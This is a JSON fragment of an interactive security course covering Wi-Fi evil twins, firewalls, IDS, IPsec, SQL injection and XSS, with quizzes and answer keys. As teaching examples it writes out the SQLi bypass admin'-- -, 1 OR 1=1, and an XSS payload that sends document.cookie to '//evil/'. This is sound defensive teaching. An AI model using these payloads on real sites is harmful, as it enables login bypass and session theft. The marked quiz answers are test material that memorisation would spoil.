            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">CLIENT</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">802.1X</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">RADIUS</text></svg>"
          },
          "artifact": {
            "caption": "hostapd.conf + wpa_cli scan_results",
            "type": "terminal",
            "body": "# hostapd.conf (lobby AP)\nssid=CORP-GUEST\nwpa=2\nwpa_key_mgmt=WPA-PSK\nrsn_pairwise=CCMP\nwpa_passphrase=welcome2026!\n\n# wpa_cli scan_results (corp laptop, lobby)\nbssid / freq / sig / flags / ssid\naa:bb:cc:00:11:22  5180  -42  <span class=\"hl\">[WPA2-EAP-CCMP][ESS]</span>    CORP-SECURE\naa:bb:cc:00:11:23  2412  -67  [WPA2-PSK-CCMP][ESS]   CORP-GUEST\n9e:44:11:02:ab:71  2412  -55  [WPA2-PSK-CCMP][ESS]   CORP-GUEST  <span class=\"err\"># other bssid, same channel</span>",
            "notes": "<p><span class=\"an\">Read</span>CORP-SECURE uses EAP; per-user credentials against RADIUS, the right design for staff. The third entry is suspicious: <strong>same SSID, different BSSID, stronger signal, same channel</strong> as the lobby AP; the shape of an evil twin waiting for auto-connect clients.</p>"
          },
          "recall": "Use Enterprise (802.1X) for per-user Wi-Fi identity. WPA3-SAE stops offline cracking, but transition mode allows downgrades. Hidden SSIDs are not security.",
          "quiz": [
            {
              "q": "Which evidence in the scan makes an evil-twin AP plausible?",
              "o": [
                "CORP-SECURE runs EAP with CCMP encryption",
                "A second CORP-GUEST BSSID on channel 1 with a stronger signal than the known lobby AP",
                "The lobby passphrase welcome2026! is dictionary-weak",
                "A -67 dBm signal level indicates packet loss"
              ],
              "a": 1,
              "why": "Same SSID, unknown BSSID, same channel, stronger signal; clients may auto-roam to it. Passphrase weakness and signal level are unrelated to impersonation.",
              "d": {
                "0": "EAP with CCMP is the expected, healthy configuration for the staff network; evidence of the GOOD AP, not an impostor. Read the flags as a story and ask which entry contradicts the network you believe you run.",
                "2": "The weak passphrase is a real finding but an orthogonal one: it enables offline cracking, not impersonation; and the impostor's AP needs no passphrase at all to harvest connection attempts and portal credentials.",
                "3": "-67 dBm on the KNOWN guest AP just means distance; a signal number becomes evidence only in COMPARISON, when two same-SSID entries differ suspiciously. One number, no context, no finding."
              }
            },
            {
              "q": "Why does WPA3-SAE resist offline dictionary attacks where WPA2-PSK does not?",
              "o": [
                "SAE encrypts the passphrase with the AP's certificate before sending it",
                "SAE uses a Diffie-Hellman style exchange, so a captured handshake contains nothing an attacker can test guesses against offline",
                "SAE requires 802.1X authentication against a RADIUS server",
                "SAE mandates CCMP-256, which PSK networks cannot negotiate"
              ],
              "a": 1,
              "why": "In WPA2-PSK, the 4-way handshake lets an attacker verify passphrase guesses offline; SAE's Dragonfly handshake binds each guess to an online exchange.",
              "d": {
                "0": "The passphrase is never transmitted in either protocol; encrypting it would change nothing because there is nothing to intercept that yields guesses. The attack tests candidate passphrases offline; state what SAE changes about THAT.",
                "2": "SAE works in personal mode with no RADIUS server whatsoever; the anti-offline-guessing property lives in the handshake mathematics, not the authentication backend. Do not move the credit to infrastructure.",
                "3": "Cipher strength never governed offline verification; WPA2 with CCMP-128 has the identical weakness, because the weakness lives in the 4-way handshake's key derivation, not in the data cipher. The exam trap is confusing cipher suites with handshakes."
              }
            },
            {
              "q": "Your guest network uses a PSK printed on the lobby wall. What is the realistic limit of that design?",
              "o": [
                "Guests cannot reach the internet through the NAT gateway",
                "Anyone holding the passphrase can decrypt captured guest traffic and impersonate the network to other guests",
                "The AP cannot enforce client isolation when PSK is enabled",
                "PSK networks are limited to CCMP-128 and WEP fallback"
              ],
              "a": 1,
              "why": "With a known PSK, a captured handshake yields the pairwise keys, and running your own AP with the same SSID is trivial. Client isolation and CCMP still work fine under PSK.",
              "d": {
                "0": "NAT and internet reachability work fine under PSK; connectivity is not what the design limits. The limit concerns who ELSE holds the secret and what holding it enables.",
                "2": "Client isolation is independent of key management; it works (or fails) under any key type, and the option's flat 'cannot' is false. Match each control to the problem it actually addresses.",
                "3": "CCMP-128 is the standard WPA2 cipher and WEP fallback would be a misconfiguration; neither follows from sharing a passphrase on a lobby wall. Stay on the secret-sharing problem the question poses."
              }
            },
            {
              "q": "Under WPA2-PSK, capturing the 4-way handshake lets an attacker test billions of passphrase guesses offline. The l1 crypto lesson explained the property of hash functions that makes this possible, and this lesson's SAE removes it. Identify both; the property, and the removal mechanism.",
              "o": [
                "Hashes are fast and deterministic, so guesses are verified in bulk offline; SAE's dragonfly exchange forces every guess to be tested in a live exchange with the AP, adding an online cost per guess",
                "Hashes are one-way, so cracking is impossible; SAE adds encryption to the handshake",
                "Collision resistance is what PSK cracking exploits; SAE uses larger digests to fix it",
                "Hashes are reversible with the right key; SAE rotates keys to prevent reversal"
              ],
              "a": 0,
              "why": "Fast, deterministic one-way hashing is exactly what makes offline wordlists viable; each guess costs one hash and one comparison, at hardware speed, with no interaction. SAE replaces the static verifier with a commit-exchange per authentication attempt, so each guess requires reaching the real AP online: the attacker's economics invert from billions of free trials to rate-limited conversations.",
              "d": {
                "1": "One-wayness does NOT prevent offline verification; it prevents REVERSING the hash to recover the input, which is a different operation from testing candidate inputs forward at scale. And SAE does not encrypt the handshake; it restructures it. Name the direction of the attack.",
                "2": "Collision resistance concerns two different inputs producing one digest; dictionary attacks never need collisions. The crackable property is computational SPEED of verification, not collision behavior.",
                "3": "Hashes are not reversible with a key; that describes encryption, and confusing the two hides the whole attack model. PSK cracking never reverses anything; it computes candidate digests and compares, and key rotation cannot slow a single offline session already captured."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "An nftables chain gets a new ban rule today, yet the banned IP still opens SSH sessions. Read the chain and say why.",
          "ctx": "chain input { type filter hook input priority 0; policy accept;\n  tcp dport 22 accept\n  tcp dport 22 ip saddr @banlist drop   # added today\n}",
          "o": [
            "nftables sets are only evaluated at daemon restart",
            "The accept above matches first; first-match-wins shadows the new drop",
            "nftables requires policy drop before any drop rule can fire",
            "The rule needs a meta l4proto tcp statement to parse the address set"
          ],
          "a": 1,
          "why": "Same first-match semantics as iptables: the blanket accept precedes the drop, so the ban never applies. Reorder or narrow the accept.",
          "d": {
            "0": "nftables sets are evaluated on every packet during the linear rule walk; 'only at restart' confuses set CONTENT updates with rule EVALUATION; membership changes apply immediately. The question is which rule matched first, and the accept is above the drop.",
            "2": "Policy accept is the fallback when NOTHING matches; specific drop rules fire regardless of the chain policy, as the artifact's own drop line proves against other subnets. Policy never gates individual rules.",
            "3": "The rule already parses and is listed in the chain, so syntax is settled; and 'tcp dport' already implies the protocol constraint meta l4proto would duplicate. When a loaded rule misbehaves, look UP the chain, not at its grammar."
          }
        },
        {
          "q": "A flat office /24 carries cardholder data, printers and guest laptops on one segment, and compliance flags it. Cheapest effective first step?",
          "o": [
            "Buy a next-generation firewall and NAT all internal traffic",
            "Create a VLAN for cardholder systems and put an ACL-controlled L3 boundary in front of it",
            "Move the whole network to IPv6 link-local addressing",
            "Install host firewalls on the printers and guests only"
          ],
          "a": 1,
          "why": "Segregate the sensitive zone and control the boundary; a VLAN plus an ACL'd L3 hop delivers most of the value without new hardware.",
          "d": {
            "0": "A NGFW with NAT changes inspection and addressing, not reachability; every host on the flat segment can still connect to the cardholder systems. The cheapest EFFECTIVE step must change who can connect to what.",
            "2": "IPv6 link-local is an addressing scheme, not a segmentation control, and it breaks management and discovery for printers and POS devices. Do not confuse renumbering with boundary enforcement.",
            "3": "Host firewalls on printers and guests leave the cardholder zone itself reachable from every compromised workstation; it hardens the wrong endpoints. The boundary belongs in front of the sensitive zone, exactly as a VLAN plus an ACL delivers."
          }
        },
        {
          "q": "Your Suricata box runs this rule and it fires constantly during a scan, but nothing is ever blocked. Which single change delivers prevention?",
          "ctx": "alert tcp $EXTERNAL_NET any -&gt; $HOME_NET 445 (msg:\"SMBv1 attempt\"; content:\"|ff|SMB\"; sid:9001;)",
          "o": [
            "Raise the rule's priority to 1 and severity to 1",
            "Move the sensor inline (IPS mode) on the path to the file servers",
            "Add nocase; and depth:0; to the content match",
            "Increase eve.json output verbosity and enable filestore"
          ],
          "a": 1,
          "why": "An alerting sensor detects; only an inline deployment can drop. Rule metadata changes ranking, not capability.",
          "d": {
            "0": "Priority and severity reorder the analyst's QUEUE; a mirrored sensor with priority 1 still cannot drop a single packet. The question asks for prevention, which is a property of deployment, not metadata.",
            "2": "nocase and depth refine WHICH traffic matches and may even increase hits; rule syntax cannot change what the engine is physically able to do with matched packets. Match the fix to capability, not to tuning.",
            "3": "More logging and filestore improve the evidence AFTER the fact; they are detection features on an engine that, off the SPAN port, still lets every SMB packet through untouched. Capability lives in the packet path."
          }
        },
        {
          "q": "A vendor IPsec tunnel builds, but traffic from vendor subnet 10.90.0.0/16 to your 10.30.0.0/16 never arrives. Most likely misconfiguration?",
          "o": [
            "Mismatched ESP encryption algorithms between the gateways",
            "Traffic selectors on one or both ends omit 10.30.0.0/16 or 10.90.0.0/16",
            "IKE version mismatch preventing phase 1 completion",
            "NAT traversal disabled on the branch gateway"
          ],
          "a": 1,
          "why": "An ESTABLISHED tunnel with no traffic is a selector problem; the INSTALLED line's subnets must cover both directions.",
          "d": {
            "0": "Algorithm mismatches prevent phase 2 from installing at all; the symptom would be total failure, not one subnet pair silent. ESTABLISHED plus selective silence is the selector signature.",
            "2": "An IKE version mismatch kills phase 1; the tunnel would never reach ESTABLISHED. This failure is downstream of establishment; read what the INSTALLED line actually covers.",
            "3": "NAT traversal matters when a NAT device sits between the gateways; disabling it breaks the tunnel entirely in that topology, not one direction's subnets. Scope failure is the precise and common case."
          }
        },
        {
          "q": "Corporate Wi-Fi uses one WPA2-PSK shared with 400 staff, and a departing contractor knows it. Fastest durable fix?",
          "o": [
            "Rotate the PSK monthly and email it to all staff",
            "Move to 802.1X/EAP with per-user credentials against RADIUS",
            "Enable MAC address filtering on the controllers",
            "Disable SSID broadcast and enable PMF"
          ],
          "a": 1,
          "why": "Per-user credentials make leaver revocation instant. PSK rotation and MAC filtering are speed bumps, not controls.",
          "d": {
            "0": "Monthly rotation by email keeps everyone; including anyone watching the mailbox; on one shared secret, and revocation remains 'wait for rotation day'. The fix must bind credentials to individuals.",
            "2": "MAC filtering is trivially spoofed; the departing contractor knows their own laptop's MAC; and it does nothing about the passphrase they memorized. A speed bump on a door the contractor still holds a key to.",
            "3": "Hiding the SSID is obscurity that probe requests defeat, and PMF hardens management frames against deauth disruption; neither revokes knowledge in a departed person's head. The control must be revocable per-person."
          }
        }
      ]
    },
    {
      "id": "webapp",
      "title": "Web & Application Security",
      "code": "APP",
      "skill": "Read a request plus the code or template that handled it, and identify the injection, XSS or access-control flaw with the correct context-aware fix.",
      "blurb": "Injection, XSS, broken access control and the headers/CSRF work that closes them.",
      "tags": "owasp injection sqlinjection xss dom xss idor access control session csrf csp headers httponly samesite",
      "subs": [
        {
          "id": "injection",
          "title": "OWASP & injection attacks",
          "mins": 12,
          "puzzle": {
            "q": "The artifact's vulnerable log line shows the payload admin'-- - authenticating as user admin. A developer 'fixes' SQLi globally by rejecting any input containing a single quote. Next week: a customer named O'Brien cannot log in, AND an auditor's payload 1 OR 1=1 -- still succeeds against an endpoint that takes a numeric id. What did the blocklist misunderstand about injection contexts?",
            "hint": "The quote is only special inside a string literal; ask what an attacker needs when the value lands in a numeric context.",
            "answer": "A quote blocklist mistakes one context (string literals) for the whole problem. Numeric contexts need no quotes at all; '1 OR 1=1' injects bare; and rejecting quotes breaks legitimate data like O'Brien while leaving every quote-free payload untouched. Context-aware construction (parameterization everywhere, allowlists for the positions that cannot be parameterized, like ORDER BY) replaces per-character panic with structure."
          },
          "analogy": {
            "model": "A prepared statement is a bank deposit slip: the form's fields are printed, you write only values into the boxes, and no amount of creative handwriting turns a value into a new instruction printed on the form.",
            "breaks": "The slip has a fixed set of boxes; SQL has positions a bound value cannot legally fill; table names, column names, sort direction; which is exactly where concatenation sneaks back in and where allowlists (not escaping) belong. And the metaphor implies one form per transaction: second-order injection is a value written on one slip and printed onto a different form later, a path the deposit-slip picture does not show."
          },
          "practice": {
            "worked": "Reconstruct the attack character by character: the code builds 'SELECT ... WHERE user=''' + user + ''' AND pass=...'. The input admin'-- - closes the user string right after admin; -- comments out everything after it, including the stray leftover quote AND the password predicate; the query reduces to 'find the row named admin', which returns row 1 and authenticates. Narrate which quote opens, which closes, and what the log's stray quote inside the comment is telling you.",
            "step2": "The login query is parameterized, but the code still builds 'SELECT * FROM orders ORDER BY ' + sortCol, where sortCol comes from a UI dropdown of column names. A pentester sends sortCol=(SELECT CASE WHEN(1=1) THEN total ELSE id END). You only need one sentence: does the parameterization fix cover this position, and why or why not?",
            "step2sol": "No; ORDER BY cannot take a bound parameter (the driver would quote it as a string literal and break the syntax), so the code concatenated, and the injected expression changed the statement's structure. The correct fix is an allowlist mapping each dropdown value to a known column name, never escaping.",
            "step3": "The sortCol allowlist ships. Finish the audit: verdict plus one-sentence reason for each pattern; (a) prepare('SELECT ... WHERE id = ?') with intval($id); (b) Model.objects.raw('... WHERE name = %s' % name); (c) cursor.execute('... WHERE id = %s', (uid,)).",
            "step3sol": "(a) Safe; binding plus an integer cast is redundant defense in depth. (b) Unsafe; percent-formatting is string assembly wearing ORM clothing; use the parameterized raw form raw(sql, [name]). (c) Safe; the tuple is the driver's value channel. The discriminator is always: does user data travel in a value channel or inside the statement string?",
            "blank": "Blank slate: you inherit a legacy codebase with 40 string-built queries and no tests. Write the audit procedure; the grep patterns, the three-way classification of each hit (safe / unsafe / needs-allowlist), and the verification test per fix; that produces a signed-off inventory, and name the two query positions that can never be parameterized."
          },
          "critique": {
            "brief": "A teammate ships this 'hardening layer' ahead of the real fix. It survives code review because it looks like defense in depth. Find the conceptual flaw.",
            "code": "def safe_query(conn, user_input):\n    # defense in depth: strip known attack patterns first\n    for pat in [\"'\", '\"', \";\", \"--\", \"/*\", \"DROP\", \"UNION\", \"SELECT\"]:\n        user_input = user_input.replace(pat, \"\")\n    # then bind as usual\n    return conn.execute(\"SELECT * FROM t WHERE name = ?\", (user_input,))",
            "fix": "The flaw is corrupting the DATA to protect a statement that is already safe: binding means the input never reaches the parser as code, so pre-mangling it adds zero security while destroying legitimate values; O'Brien, addresses with dashes, a book titled 'Selecting a Vendor'. The broken assumption is that layered mutation equals layered defense. Fix: bind alone for values, and spend the extra-layer budget on least-privileged DB accounts and generic error messages instead of input mangling."
          },
          "intro": "<p><strong>Injection</strong> happens when an application mixes untrusted user input directly into a command or database query, so the database runs the user's text as code. The classic example is <strong>SQL Injection (SQLi)</strong>. The real fix is never string filtering or blacklists; it is <strong>parameterized queries (prepared statements)</strong>.</p>",
          "explain": "<div class=\"explain\"><h4>How SQL injection works</h4><p>Suppose login code builds a query by gluing strings together: <code>SELECT * FROM users WHERE user = '\" + input + \"' AND pass = '...'</code>. If an attacker enters <code>admin'-- -</code>, the single quote closes the string early and <code>-- -</code> comments out the password check. The database logs them in as <code>admin</code> without knowing the password.</p><h4>Why prepared statements fix it permanently</h4><p><strong>Parameterized queries (prepared statements)</strong> send the SQL structure and the user's values to the database separately. The database driver treats user input strictly as plain data, never as SQL syntax, no matter how many quotes or semicolons it contains.</p><h4>Common traps</h4><ul><li>Stripping characters like <code>'</code> or <code>--</code> (denylisting) almost always has bypasses (encoding, alternative comment styles, or numeric fields that do not need quotes).</li><li>WAFs (Web Application Firewalls) are a helpful extra layer, but they never replace fixing the query in code.</li></ul></div>",
          "simple": {
            "title": "Bind, don't concat",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">INPUT</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">PARAMS</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">DATABASE</text></svg>"
          },
          "artifact": {
            "caption": "POST /login + mysql general log + the fix",
            "type": "code",
            "body": "# WAF log; the request\nPOST /login   user=admin'-- -   pass=anything\n\n# mysql general log; what the vulnerable code executes\n<span class=\"hl\">SELECT * FROM users WHERE user='admin'-- -' AND pass='anything'</span>\n<span class=\"cm\"># the comment swallows the rest; row 1 (admin) authenticates</span>\n\n# the fix; PDO prepared statement\n$stmt = $db-&gt;prepare('SELECT * FROM users WHERE user = ? AND pass = ?');\n$stmt-&gt;execute([$user, $pass]);",
            "notes": "<p><span class=\"an\">Read</span>The payload closes the string early and comments out the predicate; the log shows the stray trailing quote <strong>inside the comment</strong>. The prepared version sends input as a bound value; the driver decides escaping, not string concatenation.</p>"
          },
          "diagram": {
            "title": "Same query, two construction paths",
            "svg": "<svg viewBox=\"0 0 720 200\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"70\" width=\"140\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"90\" y=\"97\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">HTTP request</text><line x1=\"160\" y1=\"92\" x2=\"200\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"200,70 189,71 194,79\" fill=\"hsl(217 32% 30%)\"/><rect x=\"200\" y=\"30\" width=\"210\" height=\"50\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"305\" y=\"51\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">string concatenation</text><text x=\"305\" y=\"69\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">user='admin'-- -'</text><rect x=\"200\" y=\"110\" width=\"210\" height=\"50\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"305\" y=\"131\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">prepared statement</text><text x=\"305\" y=\"149\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">user = ? (bound value)</text><line x1=\"410\" y1=\"55\" x2=\"470\" y2=\"80\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"470,80 460,74 462,84\" fill=\"hsl(217 32% 30%)\"/><line x1=\"410\" y1=\"135\" x2=\"470\" y2=\"104\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"470,104 462,100 461,110\" fill=\"hsl(217 32% 30%)\"/><rect x=\"470\" y=\"70\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"545\" y=\"97\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">database</text></svg>"
          },
          "recall": "Injection happens when user data is run as code. Always use parameterized queries (prepared statements) instead of string concatenation or character blacklists.",
          "quiz": [
            {
              "q": "In the artifact's mysql log line, why does the trailing quote from the payload not cause a syntax error?",
              "o": [
                "MySQL strips unmatched quotes before parsing any statement",
                "The -- comment consumes it, along with the rest of the original predicate",
                "The database driver rewrites malformed queries before execution",
                "admin'-- - parses as a valid escaped identifier"
              ],
              "a": 1,
              "why": "Everything after -- is a comment, including the leftover quote and the password predicate; that is exactly why the login succeeds.",
              "d": {
                "0": "MySQL never strips or rewrites user quotes; malformed SQL raises syntax errors, and the artifact's log shows a clean execution, which is itself the clue that the quote was consumed somewhere. Where do '--' comments end?",
                "2": "Drivers transmit SQL verbatim; no reformation layer exists between your assembled string and the parser. If a driver quietly 'fixed' quotes, the artifact's exploit line would not have executed as an attack.",
                "3": "admin'-- - sits inside a single-quoted context and cannot parse as an identifier; identifiers are backtick- or ANSI-quoted, and the log shows a WHERE clause followed by a comment. Follow the parse, not the punctuation."
              }
            },
            {
              "q": "A teammate 'fixes' the login injection by replacing every single quote with two quotes in user input. What residual risk remains?",
              "o": [
                "None; doubling quotes is the complete fix for SQL injection",
                "Numeric contexts and clauses like ORDER BY inject without any quotes, and context-specific escaping is fragile",
                "Prepared statements become slower than manual escaping",
                "The rewrite corrupts every legitimate password containing a quote"
              ],
              "a": 1,
              "why": "Quote-doubling only covers string contexts; identifiers, numeric literals and ORDER BY positions have different injection shapes. Bind parameters instead.",
              "d": {
                "0": "If doubling quotes were complete, the entire parameterization industry would not exist; numeric and identifier contexts inject without ever opening a quote. Name the uncovered contexts instead of defending the string case.",
                "2": "Prepared statements cost one extra parse-plan round trip at most and are routinely FASTER for repeated queries; speed was never the trade. The residual risk is about coverage, not cost.",
                "3": "Doubling a quote inside a value the driver would have escaped anyway corrupts stored data ('O''Brien' stored literally); a real side effect, but it is not the SECURITY residual. The residual is the contexts the trick never touches."
              }
            },
            {
              "q": "Which code path is still injectable despite the team 'using an ORM'?",
              "o": [
                "Model.objects.filter(email=addr)",
                "$query-&gt;where('email', ':addr')",
                "$qb-&gt;raw('... WHERE name = ' . $name); raw string building inside the ORM API",
                "cursor.execute('SELECT ... WHERE id = %s', (uid,))"
              ],
              "a": 2,
              "why": "raw() passes the assembled string straight through; the other three bind parameters at the driver level.",
              "d": {
                "0": "filter(email=addr) binds addr as a query parameter in every mainstream ORM; this is the safe path the lesson wants everywhere. The injectable case must involve a string being BUILT.",
                "1": "where('email', ':addr') is the bound-parameter API; the placeholder never enters the SQL string. Tempting because it resembles templating; it is binding.",
                "3": "execute(sql, (uid,)) is the canonical parameterized call; the tuple IS the value channel. Do not flag the pattern the lesson recommends."
              }
            },
            {
              "q": "Your firewall team, hearing about the injection finding, offers egress rules so the database server can reach only the patch server. From the netsec firewall lesson: what does egress filtering change about a SUCCESSFUL SQLi on your public API; and what does it not change?",
              "o": [
                "It prevents the injection entirely by blocking the payload at the perimeter",
                "It changes the blast radius: the compromised DB session can no longer exfiltrate dumps to attacker infrastructure or beacon out; but the injection itself, reading rows and modifying data the DB account can touch, succeeds exactly as before",
                "It converts the injection into a denial of service because the DB can no longer respond",
                "It makes blind SQLi impossible because responses can no longer leave the network"
              ],
              "a": 1,
              "why": "Egress control limits what a compromised component can do OUTWARD; it never touches input handling. In-band extraction; results returned through the application's own responses; flows normally over already-allowed paths, which is precisely why parameterization remains the durable fix and egress is containment, not prevention.",
              "d": {
                "0": "The payload arrives inside an already-permitted HTTPS request; no perimeter rule inspects application semantics inside it. Ask where the injection actually EXECUTES; inside the database, behind every firewall rule you own.",
                "2": "The database answers the application over the internal connection it always uses; egress rules govern new outbound connections, not established application sessions. Nothing about the query-response cycle changes.",
                "3": "Blind SQLi's boolean and timing oracles ride the application's own HTTP responses; perfectly allowed traffic. Egress rules limit out-of-band channels, which is real but far narrower than 'impossible'."
              }
            }
          ]
        },
        {
          "id": "xss",
          "title": "Cross-site scripting",
          "mins": 11,
          "puzzle": {
            "q": "The artifact's reflected XSS fires via ?q=&lt;img src=x onerror=...&gt;. A developer adds HTML-escaping at INPUT: every stored value has &lt; and &gt; encoded in the database. The search page is now safe; but the profile page renders the same stored value inside a JavaScript string ('var displayName = \"...\";') and a NEW payload lands: \";fetch('//evil/'+document.cookie)//. No angle brackets anywhere. What does this prove about where encoding belongs?",
            "hint": "Two contexts consume one stored value: the escape for an HTML text node is not the escape for a JavaScript string literal.",
            "answer": "It proves encoding is a property of the SINK, not of the data. The value escaped for HTML text was emitted into a JS-string context, where the metacharacters are quotes and backslashes, not angle brackets; so the payload sailed through untouched. Context-aware output encoding (HTML-escape for text nodes, JSON-encode for JS strings) applied at render time is the fix; input-time escaping is a lossy bet on one future context."
          },
          "analogy": {
            "model": "Output encoding is translating for the specific listener at each door: the same sentence is rendered differently for the HTML parser at the front door, the JavaScript parser at the side door, and the URL parser at the loading dock; each grammar has its own definition of what counts as 'instruction' versus 'content'.",
            "breaks": "Translation happens at the DOOR, not at the airport where the sentence originated; encoding once on arrival locks in one grammar and corrupts the value for every other door (the profile page's double-escaping is exactly this). And some doors share walls: an attribute inside an event handler is parsed as HTML and then as JavaScript, the nested-grammar case the one-listener picture hides."
          },
          "practice": {
            "worked": "Trace the artifact end to end: payload arrives in q; the template echoes $_GET['q'] raw; the served body contains a literal <img> tag; the browser parses it as an element; onerror executes as page-origin JavaScript; fetch sends document.cookie to the attacker. Now narrate the fix line: which characters htmlspecialchars($_GET['q'], ENT_QUOTES) converts, and why quoting the attribute value is the paired requirement whenever the value lands inside one.",
            "step2": "The same page also renders 'Results for:' into <span id=out></span> via: out.textContent = q. An attacker sends the identical <img> payload. One sentence: what renders, and why?",
            "step2sol": "The payload renders as harmless visible text; textContent cannot create elements or run handlers, so this sink is structurally safe regardless of any encoding; the safety comes from the API, not from escaping.",
            "step3": "textContent is adopted for the span. Finish the review: safe or unsafe, plus the correct encoding where needed; (a) el.innerHTML = userBio; (b) el.setAttribute('title', userName); (c) location = 'https://app.corp/next?to=' + userInput; (d) eval('var x = ' + userInput).",
            "step3sol": "(a) Unsafe as written; use textContent, or sanitize with DOMPurify only if HTML is genuinely required. (b) Safe; setAttribute performs its own attribute-context escaping; a hand-built attribute STRING would not be. (c) Unsafe; percent-encode and validate the destination (open-redirect risk), since javascript: and //evil are both valid URL values. (d) Unsafe; eval has no safe encoding; replace with JSON.parse of a JSON document.",
            "blank": "Blank slate: a React app mixes dangerouslySetInnerHTML for user comments, a legacy jQuery widget that builds HTML strings, and URL parameters flowing into both. Write the review procedure; sink inventory method, per-sink encoding decision, and the CSP change that backstops what you cannot fix this sprint; delivered as a one-page ticket list with a severity for each sink."
          },
          "critique": {
            "brief": "A teammate 'fixes' the DOM-XSS finding below. The pentester confirms it is still exploitable. Find why.",
            "code": "// finding: innerHTML sink fed from the URL\nconst name = new URLSearchParams(location.search).get('name');\ndocument.getElementById('greeting').innerHTML = name;\n\n// teammate's fix\nfunction escapeHTML(s) {\n  <span class=\"err\">return s.replace(/&lt;/g, '&amp;lt;');</span>\n}",
            "fix": "The 'fix' escapes only <; an attribute-context payload such as &quot; onmouseover=alert(1)&quot; (no angle brackets) survives untouched, and unescaped &gt; still closes tags. The broken assumption is that one metacharacter defines HTML. Correct: escape & < > \" ' (or prefer textContent so no parser ever sees markup), and for attribute contexts rely on quoted attributes plus complete escaping; the lesson's context table exists precisely because partial escaping is not escaping."
          },
          "intro": "<p><strong>Cross-Site Scripting (XSS)</strong> happens when an attacker injects malicious JavaScript into a web page that runs inside another user's browser. Because the script runs under the trusted site's origin, it can read page data, make requests as the victim, and steal session tokens. Context-aware output encoding and a strong Content Security Policy (CSP) stop it.</p>",
          "explain": "<div class=\"explain\"><h4>Three types of XSS</h4><ul><li><strong>Reflected XSS</strong>: malicious script is bounced straight back from a URL parameter (like <code>/search?q=&lt;img ...&gt;</code>) into the response page.</li><li><strong>Stored XSS</strong>: the payload is saved in the database (like a comment or profile bio) and executes for everyone who views that page.</li><li><strong>DOM-based XSS</strong>: client-side JavaScript reads untrusted data (like <code>location.search</code>) and drops it into a dangerous sink like <code>innerHTML</code>.</li></ul><h4>How to stop XSS</h4><p>Encode output for the exact context where it lands (HTML body, HTML attribute, JavaScript, or URL). In browser JS, use safe APIs like <code>textContent</code> instead of <code>innerHTML</code>. Adding the <code>HttpOnly</code> flag on session cookies stops JS from reading <code>document.cookie</code>, though an XSS script can still perform actions on the victim's behalf.</p><h4>Common traps</h4><ul><li>Escaping input on the way INTO the database breaks data and misses context-specific sinks (like JS or HTML attributes). Always encode at OUTPUT time.</li></ul></div>",
          "simple": {
            "title": "Encode at output",
